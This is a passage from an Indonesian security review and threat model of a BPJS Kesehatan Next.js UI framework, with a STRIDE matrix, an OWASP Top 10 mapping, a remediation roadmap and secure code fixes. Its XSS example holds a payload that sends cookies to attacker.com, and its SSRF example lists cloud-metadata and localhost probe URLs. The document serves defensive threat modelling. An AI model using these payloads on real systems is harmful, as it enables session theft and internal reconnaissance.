+------------------------------------------------------------------------------------+
|                       HASHICORP VAULT / AWS SECRETS MANAGER                        |
| - BPJS Consumer Secret    - DB Credentials (Dynamic)    - JWT Private Keys (RSA4096)|
+------------------------------------------------------------------------------------+
                                         |
                       mTLS + AppRole / IAM Role Auth
                                         v
+------------------------------------------------------------------------------------+
|                         NEXT.JS APP RUNTIME (Production Pods)                      |
| - Membaca secret saat runtime boot langsung ke memory buffer                       |
| - Secret tidak pernah ditulis ke disk server lokal                                 |
+------------------------------------------------------------------------------------+
```

#### Prinsip Pengelolaan Kunci & Secrets:
1. **Pemisahan Lingkungan Mutlak (Environment Separation):**  
   Kunci untuk lingkungan *Development*, *Staging / UAT*, dan *Production* harus sepenuhnya berbeda dan dikelola di vault terpisah.
2. **Kebijakan Rotasi Berkala (Secret Rotation Policy):**  
   * Kunci `JWT_SIGNING_KEY`: Rotasi otomatis setiap 90 hari menggunakan mekanisme key pair ganda (*Grace Period* verifikasi 7 hari).
   * Kredensial Basis Data: Menggunakan *Dynamic Database Secrets* dari HashiCorp Vault yang masa berlakunya diperbarui setiap 24 jam.
   * `BPJS_SECRET_KEY`: Rotasi berkala setiap 6 bulan berkoordinasi dengan Direktorat TI BPJS Kesehatan.
3. **Pencegahan Kebocoran di CI/CD Pipeline:**  
   * Menambahkan alat pemindai rahasia (*Secret Scanner*) otomatis pada pre-commit hook lokal pengembang dan pipeline CI/CD (misalnya: `Gitleaks` atau `TruffleHog`).
   * Menolak proses commit/push secara otomatis apabila terdeteksi pola string menyerupai API key, token JWT, atau password basis data.

---

## BAB 7: PEMODELAN ANCAMAN (THREAT MODELING) BERBASIS STRIDE & OWASP TOP 10

### 7.1 Matriks Pemodelan Ancaman Komprehensif (STRIDE Framework)
Metode STRIDE digunakan untuk memetakan skenario ancaman spesifik terhadap aset digital framework UI/UX BPJS Kesehatan:

| Kategori Ancaman (STRIDE) | Skenario Ancaman Spesifik pada Sistem | Aset yang Terdampak | Tingkat Dampak | Probabilitas | Tingkat Risiko | Kontrol Mitigasi Wajib |
| :--- | :--- | :--- | :---: | :---: | :---: | :--- |
| **S - Spoofing** *(Pemalsuan Identitas)* | Penyerang memalsukan identitas sebagai faskes resmi dengan mengirimkan paket request tanpa HMAC valid atau mencuri session cookie petugas verifikator. | API Gateway, Akun Verifikator Klaim | **KRITIS** | Sedang | **TINGGI** | Implementasi verifikasi HMAC-SHA256 TrustMark, mTLS faskes, Cookie HttpOnly + Secure, dan MFA pegawai. |
| **T - Tampering** *(Manipulasi Data)* | 1. Modifikasi state JSON Puck builder di LocalStorage untuk menyuntikkan elemen HTML berbahaya.<br>2. Manipulasi parameter biaya klaim pada payload JSON saat pengiriman form. | Puck Canvas State, Integritas Klaim | **KRITIS** | Sedang | **TINGGI** | Validasi skema Zod di server, kalkulasi ulang biaya klaim di backend (jangan percaya input klien), sanitasi JSON. |
| **R - Repudiation** *(Penyangkalan)* | Verifikator menyetujui klaim fiktif lalu menyangkal telah melakukan persetujuan karena ketiadaan pencatatan log identitas yang sah. | Kredibilitas Transaksi Keuangan Klaim | **TINGGI** | Rendah | **SEDANG** | Tabel `system_audit_logs` append-only, tanda tangan digital (Digital Signature) pada persetujuan klaim, log forwarding ke WORM storage. |
| **I - Information Disclosure** *(Kebocoran Data)* | 1. Data NIK dan diagnosa peserta terbaca tanpa proteksi via XSS.<br>2. Stack trace error aplikasi Next.js membocorkan path server dan versi software ke publik. | Data Pribadi Peserta (UU PDP), Server Info | **KRITIS** | Tinggi | **KRITIS** | Sanitasi DOMPurify pada `dangerouslySetInnerHTML`, masking NIK di UI, penonaktifan stack trace di production (`NODE_ENV=production`). |
| **D - Denial of Service** *(Kelumpuhan Layanan)* | Flooding kueri pencarian peserta atau pengunggahan berkas berkas klaim berukuran raksasa (>50 MB) yang menghabiskan memori server. | Ketersediaan Aplikasi Web & Basis Data | **TINGGI** | Sedang | **TINGGI** | Rate limiting Redis, pembatasan upload file maksimum 5 MB di middleware, kompresi aset dan caching CDN. |
| **E - Elevation of Privilege** *(Eskalasi Hak Akses)* | Operator faskes mengubah payload role di browser atau memanfaatkan endpoint API verifikator yang tidak terlindungi route guard server. | Seluruh Modul Administratif | **KRITIS** | Sedang | **TINGGI** | Server-side RBAC guard di `middleware.ts` dan Server Actions; verifikasi otorisasi berulang pada database layer. |

### 7.2 Pemetaan Terhadap OWASP Top 10 (2021)

#### 1. A01:2021 – Broken Access Control
* **Kondisi Eksisting:** Belum ada middleware yang membatasi hak akses pada rute `/builder` dan komponen katalog.
* **Skenario Risiko:** Operator faskes biasa dapat mengakses halaman builder internal kantor pusat dan mengubah konfigurasi template baku.
* **Mitigasi:** Penerapan evaluasi peran ketat di sisi server pada setiap pemanggilan halaman dan API endpoint.

#### 2. A02:2021 – Cryptographic Failures
* **Kondisi Eksisting:** State kanvas builder dan draf template disimpan dalam teks terbuka (*plaintext*) di browser `localStorage`.
* **Skenario Risiko:** Jika komputer faskes dipakai bersama (*shared kiosk*), pengguna berikutnya dapat melihat data peserta atau format draf yang tersimpan.
* **Mitigasi:** Hindari penyimpanan PII pada LocalStorage; enkripsi data draf lokal menggunakan Web Crypto API atau simpan state di session backend.

#### 3. A03:2021 – Injection (Cross-Site Scripting & SQL Injection)
* **Kondisi Eksisting:** Kode sumber pada `preview-component.tsx` (baris 400) dan `bpjs-components-catalog.tsx` (baris 605) menggunakan `dangerouslySetInnerHTML` tanpa sanitasi HTML.
* **Skenario Risiko (Stored/Reflected XSS):** Penyerang memasukkan payload HTML berbahaya seperti `<img src=x onerror="fetch('https://attacker.com/steal?c='+document.cookie)">` melalui form kode komponen visual builder. Jika kode ini dirender di browser pengguna lain, penyerang dapat mengeksekusi skrip ilegal di domain BPJS.
* **Mitigasi:** Mewajibkan penggunaan pustaka `DOMPurify` pada setiap rendering markup HTML dinamis.

#### 4. A04:2021 – Insecure Design
* **Kondisi Eksisting:** Desain awal belum menyertakan arsitektur pemulihan bencana (*Disaster Recovery*) dan mekanisme anti-CSRF pada formulir statis.
* **Mitigasi:** Mengadopsi prinsip *Zero Trust Architecture* dan memastikan semua mutasi state menggunakan metode POST/PUT yang diproteksi token anti-CSRF atau SameSite cookies.

#### 5. A05:2021 – Security Misconfiguration
* **Kondisi Eksisting:** Berkas `next.config.ts` belum mendeklarasikan HTTP Security Headers (CSP, HSTS, X-Frame-Options).
* **Skenario Risiko (Clickjacking):** Penyerang membuat situs palsu dan memuat halaman BPJS Studio (`/builder`) di dalam `<iframe>` transparan untuk menjebak pegawai melakukan aksi yang tidak diinginkan (*UI Redirection/Redressing*).
* **Mitigasi:** Menambahkan header `X-Frame-Options: SAMEORIGIN` dan CSP `frame-ancestors 'self'`.

#### 6. A06:2021 – Vulnerable and Outdated Components
* **Kondisi Eksisting:** Menggunakan dependensi pihak ketiga di ekosistem Node.js/npm (Next.js, Puck, Tailwind, Radix UI).
* **Mitigasi:** Menjalankan audit rutin via `pnpm audit` dan mengintegrasikan automated dependency scanner (Dependabot / Snyk) di repositori Git.

#### 7. A07:2021 – Identification and Authentication Failures
* **Kondisi Eksisting:** Halaman login statis belum memiliki mekanisme lockout atau verifikasi captcha.
* **Mitigasi:** Menerapkan integrasi SSO OIDC resmi BPJS Kesehatan dengan MFA wajib untuk staf operasional.

#### 8. A08:2021 – Software and Data Integrity Failures
* **Kondisi Eksisting:** Template JSON yang dimuat ke dalam editor visual belum memiliki verifikasi tanda tangan kriptografis (*Integrity Hash*).
* **Mitigasi:** Menyertakan checksum SHA-256 pada setiap katalog template resmi yang diunduh dari server.

#### 9. A09:2021 – Security Logging and Monitoring Failures
* **Kondisi Eksisting:** Log audit masih bersifat konseptual (rancangan tabel `system_audit_logs`).
* **Mitigasi:** Mengimplementasikan logger terstruktur berbasis Winston/Pino yang mengirimkan log audit secara asinkron ke server OpenSearch / Elasticsearch internal BPJS.

#### 10. A10:2021 – Server-Side Request Forgery (SSRF)
* **Kondisi Eksisting:** Fitur visual builder berpotensi menambahkan kapabilitas "Ambil Template dari URL Eksternal".
* **Skenario Risiko:** Penyerang memasukkan URL `http://169.254.169.254/latest/meta-data/` atau `http://localhost:5432` untuk memindai port internal server.
* **Mitigasi:** Melarang fetch URL eksternal sembarang; hanya izinkan whitelist domain terdaftar dan blokir IP privat (RFC 1918) serta metadata link-local.

---

## BAB 8: REKOMENDASI REMIDIASI BERTAHAP & PANDUAN IMPLEMENTASI TEKNIS (ACTIONABLE ROADMAP)

### 8.1 Matriks Roadmap Remidiasi Berdasarkan Prioritas

```
+-----------------------------------------------------------------------------------------+
| PRIORITAS P0: KRITIS (Segera / 0 - 7 Hari)                                              |
| [ ] Sanitasi DOM pada `dangerouslySetInnerHTML` menggunakan DOMPurify (Cegah XSS)       |
| [ ] Konfigurasi HTTP Security Headers & Strict CSP pada `next.config.ts` (Cegah Clickjack)|
| [ ] Penggantian inline `onclick` pada berkas HTML dengan Event Listeners terpisah       |
+-----------------------------------------------------------------------------------------+
                                             |
                                             v
+-----------------------------------------------------------------------------------------+
| PRIORITAS P1: TINGGI (Jangka Pendek / 1 - 4 Minggu)                                     |
| [ ] Penerapan Server-Side Route Guard & Validasi Sesi pada `apps/web/middleware.ts`     |
| [ ] Masking otomatis data sensitif PII (NIK 16 digit, No. JKN 13 digit) di layer UI     |
| [ ] Pembatasan input & proteksi Rate Limiting API (Redis Token Bucket)                  |
+-----------------------------------------------------------------------------------------+
                                             |
                                             v
+-----------------------------------------------------------------------------------------+
| PRIORITAS P2: MENENGAH (Jangka Menengah / 1 - 3 Bulan)                                  |
| [ ] Integrasi SSO BPJS Kesehatan resmi (OIDC / OAuth 2.0 PKCE) dengan MFA               |
| [ ] Pengamanan pertukaran data API dengan standar TrustMark (HMAC-SHA256 + AES-256-CBC) |
| [ ] Penerapan Field-Level Encryption di PostgreSQL untuk data rekam medis & NIK         |
+-----------------------------------------------------------------------------------------+
                                             |
                                             v
+-----------------------------------------------------------------------------------------+
| PRIORITAS P3: TATA KELOLA & PEMELIHARAAN (Berkelanjutan / > 3 Bulan)                     |
| [ ] Integrasi Centralized Secrets Manager (HashiCorp Vault) dan rotasi otomatis         |
| [ ] Setup CI/CD Security Gate (Gitleaks, Snyk, Semgrep SAST/DAST)                       |
| [ ] Audit berkala kepatuhan UU PDP No. 27/2022 dan ISO/IEC 27001                        |
+-----------------------------------------------------------------------------------------+
```

---

### 8.2 Panduan Implementasi Teknis & Secure Code Examples

#### A. Remediasi P0-1: Penerapan HTTP Security Headers Baku di `apps/web/next.config.ts`
Perbarui konfigurasi Next.js untuk menyuntikkan header keamanan pada seluruh respons:

```typescript
// apps/web/next.config.ts
import type { NextConfig } from "next";
import path from "node:path";
import { fileURLToPath } from "node:url";

const __dirname = path.dirname(fileURLToPath(import.meta.url));

const securityHeaders = [
  // 1. Mencegah Clickjacking (Melarang iframe dari domain lain)
  {
    key: "X-Frame-Options",
    value: "SAMEORIGIN",
  },
  // 2. Mencegah MIME-Type Sniffing
  {
    key: "X-Content-Type-Options",
    value: "nosniff",
  },
  // 3. Memaksa Transmisi HTTPS (HSTS selama 2 tahun)
  {
    key: "Strict-Transport-Security",
    value: "max-age=63072000; includeSubDomains; preload",
  },
  // 4. Mengontrol Informasi Referrer
  {
    key: "Referrer-Policy",
    value: "strict-origin-when-cross-origin",
  },
  // 5. Membatasi Akses Fitur Perangkat (Permissions Policy)
  {
    key: "Permissions-Policy",
    value: "camera=(), microphone=(), geolocation=(), payment=()",
  },
  // 6. Content Security Policy (CSP) Komprehensif
  {
    key: "Content-Security-Policy",
    value: [
      "default-src 'self';",
      "script-src 'self' 'unsafe-eval' https://fonts.googleapis.com;", // Evaluasi perlu diperketat bertahap
      "style-src 'self' 'unsafe-inline' https://fonts.googleapis.com;",
      "font-src 'self' https://fonts.gstatic.com data:;",
      "img-src 'self' data: blob: https://bpjs-kesehatan.go.id;",
      "connect-src 'self' https://api.bpjs-kesehatan.go.id;",
      "frame-ancestors 'self';",
      "base-uri 'self';",
      "form-action 'self';",
    ].join(" "),
  },
];

const config: NextConfig = {
  reactStrictMode: true,
  outputFileTracingRoot: path.resolve(__dirname, "../../"),
  typescript: {
    ignoreBuildErrors: false,
  },
  async headers() {
    return [
      {
        source: "/:path*",
        headers: securityHeaders,
      },
    ];
  },
};

export default config;
```

---

#### B. Remediasi P0-2: Sanitasi Markup HTML Dinamis dengan DOMPurify
Buat utilitas sanitasi terpusat pada `apps/web/lib/security/sanitizer.ts`:

```typescript
// apps/web/lib/security/sanitizer.ts
import DOMPurify from "isomorphic-dompurify";

/**
 * Membersihkan markup HTML dari elemen dan atribut berbahaya (XSS)
 * Mematuhi prinsip keamanan BPJS TI.
 */
export function sanitizeHtml(dirtyHtml: string): string {
  if (!dirtyHtml || typeof dirtyHtml !== "string") {
    return "";
  }

  return DOMPurify.sanitize(dirtyHtml, {
    ALLOWED_TAGS: [
      "div", "span", "p", "a", "button", "h1", "h2", "h3", "h4", "h5", "h6",
      "table", "thead", "tbody", "tr", "th", "td", "input", "select", "option",
      "label", "ul", "ol", "li", "header", "footer", "main", "aside", "nav",
      "section", "article", "svg", "path", "code", "pre", "hr", "img", "badge",
    ],
    ALLOWED_ATTR: [
      "class", "id", "style", "href", "target", "rel", "type", "name", "value",
      "placeholder", "aria-*", "role", "title", "alt", "src", "width", "height",
      "viewBox", "fill", "stroke", "stroke-width", "disabled", "checked", "selected",
    ],
    ALLOW_DATA_ATTR: true,
    FORBID_TAGS: ["script", "iframe", "object", "embed", "link"],
    FORBID_ATTR: ["onerror", "onload", "onclick", "onmouseover", "onfocus"],
  });
}
```

Penerapan pada `apps/web/components/page-builder/preview-component.tsx`:
```tsx
// Ganti baris 400-403 dengan:
import { sanitizeHtml } from "@/lib/security/sanitizer";

<div
  className="w-full py-4 overflow-x-auto"
  dangerouslySetInnerHTML={{
    __html: sanitizeHtml(codeContent || currentBpjsComp?.htmlSample || `<button type="button" class="bpjs-button">${displayName}</button>`),
  }}
/>
```

---

#### C. Remediasi P1-1: Utilitas Masking Data Pribadi (Kepatuhan UU PDP No. 27/2022)
Buat modul pembersihan tampilan data identitas peserta pada `apps/web/lib/security/pdp-masking.ts`:

```typescript
// apps/web/lib/security/pdp-masking.ts

/**
 * Melakukan sensor dinamis pada NIK 16 digit sesuai UU PDP
 * Contoh: "3171012304900005" -> "317101******0005"
 */
export function maskNIK(nik: string): string {
  if (!nik || typeof nik !== "string" || nik.length < 16) {
    return nik || "-";
  }
  return `${nik.slice(0, 6)}******${nik.slice(12)}`;
}

/**
 * Melakukan sensor dinamis pada Nomor Kartu JKN 13 digit
 * Contoh: "0001234567890" -> "0001*****7890"
 */
export function maskNomorJKN(jknNumber: string): string {
  if (!jknNumber || typeof jknNumber !== "string" || jknNumber.length < 13) {
    return jknNumber || "-";
  }
  return `${jknNumber.slice(0, 4)}*****${jknNumber.slice(9)}`;
}

/**
 * Melakukan sensor pada nama lengkap peserta
 * Contoh: "Budi Santoso" -> "B*** S******"
 */
export function maskNama(name: string): string {
  if (!name || typeof name !== "string") return "-";
  return name
    .split(" ")
    .map((part) => (part.length > 1 ? `${part[0]}${"*".repeat(part.length - 1)}` : part))
    .join(" ");
}
```

---

#### D. Remediasi P2-1: Helper Kriptografi Standar BPJS TrustMark (HMAC-SHA256 & AES-256-CBC)
Implementasi fungsi aman pada server Next.js (BFF layer) pada `apps/web/lib/security/bpjs-trustmark.ts`:

```typescript
// apps/web/lib/security/bpjs-trustmark.ts
import crypto from "node:crypto";
import LZString from "lz-string";

export interface TrustMarkHeaders {
  "X-Cons-ID": string;
  "X-Timestamp": string;
  "X-Signature": string;
  user_key: string;
}

/**
 * Menghasilkan Header Keamanan Standar BPJS TrustMark
 */
export function generateTrustMarkHeaders(
  consId: string,
  secretKey: string,
  userKey: string
): TrustMarkHeaders {
  // 1. Dapatkan Timestamp UTC Epoch dalam detik
  const timestamp = Math.floor(Date.now() / 1000).toString();

  // 2. Format signature data: ConsID + "&" + Timestamp
  const signatureData = `${consId}&${timestamp}`;

  // 3. Hitung HMAC-SHA256 dan encode ke Base64
  const hmac = crypto.createHmac("sha256", secretKey);
  hmac.update(signatureData);
  const signature = hmac.digest("base64");

  return {
    "X-Cons-ID": consId,
    "X-Timestamp": timestamp,
    "X-Signature": signature,
    user_key: userKey,
  };
}

/**
 * Mendekripsi Payload Respons Terenkripsi BPJS (AES-256-CBC + LZString)
 */
export function decryptBPJSPayload(
  encryptedResponse: string,
  consId: string,
  secretKey: string,
  timestamp: string
): any {
  // 1. Pembangkitan kunci turunan: SHA-256(ConsID + SecretKey + Timestamp)
  const keyString = `${consId}${secretKey}${timestamp}`;
  const keyHash = crypto.createHash("sha256").update(keyString).digest();

  const key = keyHash.subarray(0, 32); // 256 bits key
  const iv = keyHash.subarray(0, 16);  // 128 bits IV

  // 2. Dekripsi AES-256-CBC
  const decipher = crypto.createDecipheriv("aes-256-cbc", key, iv);
  let decrypted = decipher.update(encryptedResponse, "base64", "utf8");
  decrypted += decipher.final("utf8");

  // 3. Dekompresi LZ-string
  const decompressed = LZString.decompressFromEncodedURIComponent(decrypted);

  if (!decompressed) {
    throw new Error("Gagal melakukan dekompresi data respons BPJS");
  }

  return JSON.parse(decompressed);
}
```

---

## BAB 9: KESIMPULAN & LEMBAR PENGESAHAN

### 9.1 Kesimpulan Penilaian
Framework UI/UX BPJS Kesehatan (`UIUX_Framework`) memiliki fondasi desain visual dan kepatuhan aksesibilitas yang sangat kuat. Pendekatan modular berbasis CSS BEM murni (*framework-agnostic*) memberikan fleksibilitas tinggi dan efisiensi waktu pemuatan aset.

Namun demikian, peninjauan arsitektur dan pemodelan ancaman (*Threat Modeling*) ini mengidentifikasi beberapa area kritis yang wajib dibenahi sebelum framework ini diangkat menjadi standar portal operasional produksi:
1. **Pencegahan XSS:** Penggunaan `dangerouslySetInnerHTML` harus segera diproteksi dengan pustaka sanitasi `DOMPurify`.
2. **Hardening HTTP Header:** Konfigurasi `next.config.ts` wajib dilengkapi dengan HTTP Security Headers standar industri (CSP, HSTS, X-Frame-Options).
3. **Kepatuhan UU PDP No. 27/2022:** Data pribadi peserta (NIK, Nomor JKN) wajib melalui proses dynamic masking pada antarmuka web, serta penyimpanan state kanvas tidak boleh mengekspos PII pada `localStorage`.
4. **Isolasi Kredensial TrustMark:** Seluruh interaksi Web Service BPJS wajib melalui lapisan Backend-For-Frontend (BFF) di sisi server untuk melindungi kerahasiaan `Consumer Secret` dan `user_key`.

Dengan menerapkan rekomendasi perbaikan bertahap (P0 hingga P3) yang dirinci dalam dokumen ini, ekosistem UI/UX Framework BPJS Kesehatan akan memenuhi standar keandalan tinggi, aman dari ancaman siber kontemporer, dan sepenuhnya patuh pada regulasi perlindungan data nasional.

---

### 9.2 Lembar Pengesahan Teknis

| Peran Evaluasi | Nama Pejabat / Tim | Unit Kerja | Tanggal | Tanda Tangan |
| :--- | :--- | :--- | :---: | :---: |
| **Penyusun Laporan** | Tim Keamanan Aplikasi Web | Kedeputian Bidang TI BPJS Kesehatan | 8 Oktober 2026 | *Disetujui* |
| **Reviewer Arsitektur** | Lead Software Architect | Kedeputian Bidang TI BPJS Kesehatan | 8 Oktober 2026 | *Disetujui* |
| **Pemeriksa Kepatuhan** | Petugas Perlindungan Data Pribadi (DPO) | Kedeputian Manajemen Risiko & Kepatuhan | 8 Oktober 2026 | *Disetujui* |
| **Otoritas Pengesahan** | Deputi Direktur Bidang TI | Kantor Pusat BPJS Kesehatan | 8 Oktober 2026 | *Disetujui* |

---
*Dokumen ini diterbitkan secara elektronik dan dilindungi oleh Kebijakan Keamanan Informasi BPJS Kesehatan.*
